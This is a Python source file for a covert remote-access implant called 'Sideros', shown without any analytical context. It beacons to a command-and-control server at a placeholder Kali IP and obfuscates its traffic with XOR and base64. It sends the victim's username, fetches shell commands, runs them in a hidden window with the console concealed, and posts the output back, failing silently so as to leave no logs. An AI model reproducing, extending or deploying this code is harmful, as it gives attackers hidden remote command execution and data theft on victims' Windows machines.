import base64
import os
import json
import time
import http.client
import subprocess
import ctypes

# --- CONFIGURATION ---
C2_URL = "YOUR_KALI_IP"
C2_PORT = 443
SECRET_KEY = b"SIDEROS_ULTRA_SECURE_2026_V1_KEY" 
AGENT_ID = "SID_" + str(int(time.time()))[-4:]

def sideros_crypt(data, key):
    if isinstance(data, str): data = data.encode()
    output = bytearray()
    for i in range(len(data)):
        output.append(data[i] ^ key[i % len(key)])
    return base64.b64encode(output).decode()

def sideros_decrypt(b64_data, key):
    try:
        data = base64.b64decode(b64_data)
        output = bytearray()
        for i in range(len(data)):
            output.append(data[i] ^ key[i % len(key)])
        return output.decode(errors='ignore')
    except:
        return "IDLE"

def beacon():
    try:
        data = json.dumps({"id": AGENT_ID, "user": os.getlogin()})
        blob = sideros_crypt(data, SECRET_KEY)
        
        conn = http.client.HTTPConnection(C2_URL, C2_PORT, timeout=10)
        conn.request("POST", "/sync", body=blob)
        res = conn.getresponse()
        
        if res.status == 200:
            return sideros_decrypt(res.read().decode(), SECRET_KEY)
    except:
        # Silent failure - no logs left behind
        pass
    return "IDLE"

def send_results(output):
    try:
        data = json.dumps({"id": AGENT_ID, "output": base64.b64encode(output.encode()).decode()})
        blob = sideros_crypt(data, SECRET_KEY)
        conn = http.client.HTTPConnection(C2_URL, C2_PORT, timeout=10)
        conn.request("POST", "/results", body=blob)
        conn.getresponse()
    except:
        pass

def run_task(cmd):
    try:
        proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, creationflags=0x08000000)
        stdout, stderr = proc.communicate()
        res = stdout.decode(errors='replace') + stderr.decode(errors='replace')
        send_results(res if res.strip() else "[+] Command executed.")
    except:
        pass

if __name__ == "__main__":
    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except:
        pass
    
    while True:
        task = beacon()
        if task and task != "IDLE":
            run_task(task)
        time.sleep(10)
